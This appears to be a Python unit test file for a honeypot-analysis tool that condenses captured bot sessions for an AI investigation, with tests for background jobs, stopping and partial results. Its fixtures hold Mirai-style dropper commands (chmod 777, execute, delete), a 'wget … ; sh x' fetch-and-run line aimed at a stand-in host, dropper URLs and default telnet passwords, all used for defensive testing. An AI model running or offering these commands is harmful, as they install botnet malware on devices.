# SPDX-License-Identifier: GPL-2.0-or-later
# Copyright (C) 2026 The LanPulse authors
"""IP AI investigation: bot evidence stays small enough for one model call, runs in the background with progress,
can be stopped, and keeps what the model finished when it goes quiet."""
import json
import pathlib
import socket
import sys
import threading
import time
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from types import SimpleNamespace as NS
from unittest.mock import patch

ROOT = pathlib.Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

import analyst
from test_ai_live_calls import FakeOllama

SRC = "198.51.100.7"
DIRS = ["/tmp", "/var", "/dev", "/mnt", "/usr", "/boot", "/home", "/etc"]
CMDS = ["enable", "system", "shell", "sh"] + [f">{d}/0 && chmod 777 {d}/0 && {d}/0 && cd {d}/; rm 0" for d in DIRS]


def bot_session(i: int, cmds=CMDS) -> dict:
    """A Cowrie session record shaped like HoneyAnalysis.session(): commands, a timeline copy of them, a glossary."""
    return {"id": f"s{i}", "sensor": "pi", "ip": SRC, "port": 23, "proto": "telnet", "start": 1_790_000_000 + i * 600,
            "duration": 30 + i % 3, "client": "", "hassh": "", "logins": [{"u": "root", "p": ["xc3511", "vizxv"][i % 2], "ok": True}],
            "commands": list(cmds), "files": [{"sha256": "a" * 64, "name": "bins.sh", "url": "http://198.51.100.7/bins.sh",
                                               "dir": "download", "url_defanged": "hxxp://198[.]51[.]100[.]7/bins[.]sh"}],
            "tags": ["make-executable"], "score": 40,
            "iocs": {"urls": [{"value": "http://198.51.100.7/bins.sh", "defanged": "hxxp://..."}], "ips": []},
            "timeline": [{"sequence": n, "kind": "command", "evidence": c, "summary": "Makes a file executable"}
                         for n, c in enumerate(cmds)],
            "timeline_note": "Sequence is reconstructed.",
            "tag_info": {"make-executable": {"label": "Makes a file executable", "attack": "T1222.002", "weight": 15},
                         **{f"other-{k}": {"label": "x" * 40, "attack": "T0000", "weight": 1} for k in range(20)}}}


def sample() -> dict:
    return {"sha256": "a" * 64, "md5": "b" * 32, "size": 6000, "type": "script (#!/bin/sh)", "families": ["mirai"],
            "strings": ["line %d of the dropper" % i for i in range(800)],
            "iocs": {"urls": [{"value": "http://198.51.100.7/bins/sora.arm", "defanged": "hxxp://..."}]},
            "yara": {"scan_status": "done", "matches": [{"rule": "Mirai_Loader", "tags": ["mirai"], "strings": ["$a"] * 50}]},
            "deobfuscation": {"downloads": [{"tool": "wget", "url": "http://198.51.100.7/bins/sora.arm"}] * 30, "techniques": []},
            "sessions": [{"id": f"s{i}", "ip": SRC, "start": 0} for i in range(60)]}


class LeanEvidence(unittest.TestCase):
    def test_bot_sessions_that_did_the_same_thing_are_merged_keeping_every_id_and_login(self):
        sessions = [bot_session(i) for i in range(60)] + [bot_session(99, CMDS + ["echo only-here"])]
        lean = analyst.lean_ip_evidence({"cowrie_session_records": sessions})
        recs = lean["cowrie_session_records"]
        self.assertEqual(len(recs), 2)
        merged = next(r for r in recs if r.get("identical_sessions"))
        self.assertEqual(merged["identical_sessions"], 60)
        self.assertEqual(merged["session_ids"], [f"s{i}" for i in range(60)])
        self.assertEqual(merged["commands"], CMDS)
        self.assertEqual(sorted(l["p"] for l in merged["logins"]), ["vizxv", "xc3511"])
        self.assertEqual(sum(l.get("count", 1) for l in merged["logins"]), 60)
        self.assertIn("sessions_per_day", merged)                 # 60 > the 50 start times kept one by one
        self.assertTrue(any("echo only-here" in r.get("commands", []) for r in recs))
        self.assertNotIn("timeline", json.dumps(recs))
        self.assertEqual(lean["session_tag_meanings"]["make-executable"]["attack"], "T1222.002")

    def test_nothing_the_answer_is_checked_against_is_lost(self):
        """Every distinct command, password, URL, hash and ATT&CK ID in the full evidence is still there after merging,
        so the ATT&CK guard and the model see the same facts; only copies and repeats go."""
        import re
        sessions = [bot_session(i) for i in range(60)] + [bot_session(99, CMDS + ["wget http://198.51.100.9/x; sh x"])]
        raw = {"cowrie_session_records": sessions, "captured_sample_static_analysis": [sample()]}
        before, after = json.dumps(raw), json.dumps(analyst.lean_ip_evidence(raw))
        facts = set(re.findall(r"T\d{4}(?:\.\d{3})?", before))
        for s in sessions:
            facts.update(s["commands"])
            facts.update(l["p"] for l in s["logins"])
            facts.update(f["url"] for f in s["files"])
            facts.update(f["sha256"] for f in s["files"])
        facts.update(["http://198.51.100.7/bins/sora.arm", "Mirai_Loader", "mirai"])
        missing = [f for f in facts if json.dumps(f)[1:-1] not in after]
        self.assertEqual(missing, [])
        merged = next(r for r in analyst.lean_ip_evidence(raw)["cowrie_session_records"] if r.get("identical_sessions"))
        self.assertEqual(merged["score_range"], [40, 40])

    def test_sample_keeps_verdicts_and_indicators_not_string_dump(self):
        lean = analyst.lean_ip_evidence({"captured_sample_static_analysis": [sample()]})
        rec = lean["captured_sample_static_analysis"][0]
        self.assertEqual(rec["yara"]["matches"], [{"rule": "Mirai_Loader", "tags": ["mirai"]}])
        self.assertEqual(rec["iocs"], {"urls": ["http://198.51.100.7/bins/sora.arm"]})
        self.assertEqual(rec["payload_downloads"], ["http://198.51.100.7/bins/sora.arm"])
        self.assertEqual(rec["families"], ["mirai"])
        self.assertNotIn("strings", rec)
        self.assertNotIn("sessions", rec)

    def test_sixty_bot_visits_fit_one_model_call(self):
        ctx = {"honeypot": {"total": 60, "evidence_sessions": [bot_session(i) for i in range(60)], "sample_evidence": [sample()]}}
        data = {"count": 2000, "recent": [{"t": 1_790_000_000 + i * 37, "dport": 23, "proto": "TCP", "action": "blocked",
                                           "detail": "ET SCAN Mirai"} for i in range(2000)]}
        text = analyst.format_ip_evidence(SRC, data, ctx)
        before = int(text.split("Evidence size ", 1)[1].split(" ")[0].replace(",", ""))
        self.assertLess(len(text), before / 10)
        self.assertEqual(analyst._ollama_context_error(analyst.IP_AGENT_SYSTEM_PROMPT, text, reserve=4096), "")
        self.assertIn("per_day", text)                         # 2,000 timestamps become counts per day

    def test_small_repeat_groups_still_keep_every_timestamp(self):
        out = analyst.compact_ip_evidence([{"t": t, "dport": 22} for t in (5, 9, 20)])[0]
        self.assertEqual(out["t_gaps"], [4, 11])


def fake_nm(url: str) -> NS:
    return NS(settings={"ai": {"enabled": True, "provider": "ollama", "model": "m", "base_url": url}},
              threats=NS(investigate=lambda ip: {"count": 1, "recent": [], "targets": []}, raw_events=lambda ip: [],
                         ip_context=lambda ip: {"context": {}}, c2_loaded=0, known_c2=lambda ip: None),
              honeypot=NS(detail=lambda ip, full=False: {"total": 0}),
              honeyan=NS(ip_evidence=lambda ip: {"evidence_sessions": [bot_session(i) for i in range(5)], "sample_evidence": []}),
              devices={}, public_scans=NS(list=lambda: []))


def wait_for(ip, done, limit=10.0):
    end = time.time() + limit
    seen = []
    while time.time() < end:
        j = analyst.ip_investigation(ip)
        seen.append(j)
        if done(j):
            return j, seen
        time.sleep(0.05)
    raise AssertionError(f"timed out; last state {seen[-1] if seen else None}")


class BackgroundJob(unittest.TestCase):
    def setUp(self):
        analyst._ip_jobs.clear()

    def test_runs_in_background_reports_progress_and_finishes(self):
        fake = FakeOllama(["Risk: high. Mirai-style loader."], delay=0.6)
        try:
            ip = "198.51.100.21"
            first = analyst.start_ip_investigation(fake_nm(fake.url), ip)
            self.assertEqual(first["state"], "running")
            self.assertNotIn("run", first)
            j, seen = wait_for(ip, lambda j: j["state"] != "running")
            self.assertEqual(j["state"], "done", j)
            self.assertIn("Mirai-style", j["answer"])
            self.assertTrue(any(s.get("phase") == "waiting" and s.get("prompt_tokens") for s in seen))
            self.assertTrue(fake.requests[0]["stream"])
            self.assertNotIn("think", fake.requests[0])          # the answer itself keeps the model's own setting
        finally:
            fake.close()

    def test_stop_aborts_the_model_call(self):
        fake = FakeOllama([], delay=30)
        try:
            ip = "198.51.100.22"
            analyst.start_ip_investigation(fake_nm(fake.url), ip)
            wait_for(ip, lambda j: j.get("phase") == "waiting" and fake.requests)
            analyst.stop_ip_investigation(ip)
            j, _ = wait_for(ip, lambda j: j["state"] != "running", 5)
            self.assertEqual(j["state"], "stopped")
            self.assertTrue(fake.went_away.wait(3))
        finally:
            fake.close()

    def test_a_model_that_goes_quiet_returns_what_it_wrote(self):
        class Quiet(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *a):
                pass

            def do_POST(self):
                self.rfile.read(int(self.headers["Content-Length"]))
                self.send_response(200)
                self.send_header("Transfer-Encoding", "chunked")
                self.end_headers()
                d = (json.dumps({"message": {"content": "Observed: 5 telnet sessions ran chmod 777 droppers."}, "done": False}) + "\n").encode()
                self.wfile.write(b"%x\r\n%s\r\n" % (len(d), d))
                self.wfile.flush()
                time.sleep(3)
        srv = ThreadingHTTPServer(("127.0.0.1", 0), Quiet)
        srv.daemon_threads = True
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            ip = "198.51.100.23"
            with patch.object(analyst, "IP_IDLE_SECONDS", 0.5):
                analyst.start_ip_investigation(fake_nm(f"http://127.0.0.1:{srv.server_address[1]}"), ip)
                j, seen = wait_for(ip, lambda j: j["state"] != "running")
            self.assertEqual(j["state"], "partial", j)
            self.assertIn("PARTIAL RESULT", j["answer"])
            self.assertIn("chmod 777 droppers", j["answer"])
            self.assertTrue(any("chmod 777" in (s.get("draft") or "") for s in seen))   # shown live while writing
        finally:
            srv.shutdown()

    def test_only_one_run_per_address(self):
        fake = FakeOllama([], delay=2)
        try:
            ip = "198.51.100.24"
            analyst.start_ip_investigation(fake_nm(fake.url), ip)
            self.assertIn("already running", analyst.start_ip_investigation(fake_nm(fake.url), ip)["error"])
            analyst.stop_ip_investigation(ip)
            wait_for(ip, lambda j: j["state"] != "running")
        finally:
            fake.close()


class Thinking(unittest.TestCase):
    def test_note_taking_steps_skip_thinking_and_old_ollama_is_asked_again_without_it(self):
        bodies = []

        def fake_stream(base, payload, first, idle, handle, progress, on_text=None):
            bodies.append(dict(payload))
            if "think" in payload and len(bodies) == 1:
                import io
                import urllib.error
                raise urllib.error.HTTPError(base, 400, "think not supported", {}, io.BytesIO(b""))
            return {"message": {"content": "notes"}, "prompt_eval_count": 10}
        cfg = {"provider": "ollama", "base_url": "http://127.0.0.1:9", "model": "m"}
        with patch.object(analyst, "_ollama_chat_stream", side_effect=fake_stream):
            run = analyst._IpRun(cfg)
            self.assertEqual(run.ask("evidence", "chunk 1/3", think=False), "notes")
        self.assertIs(bodies[0]["think"], False)
        self.assertNotIn("think", bodies[1])

    def test_chunk_size_grows_with_the_context(self):
        big = {"records": [{"detail": "x" * 900, "n": i} for i in range(300)]}     # ~280 KB of evidence
        small_ctx = analyst._ip_evidence_chunks(big, max_chars=max(12000, (32768 - 6144) * 3 - 2000))
        self.assertLessEqual(len(small_ctx), 4)       # used to be 16+ parts at 18,000 characters each


if __name__ == "__main__":
    unittest.main()
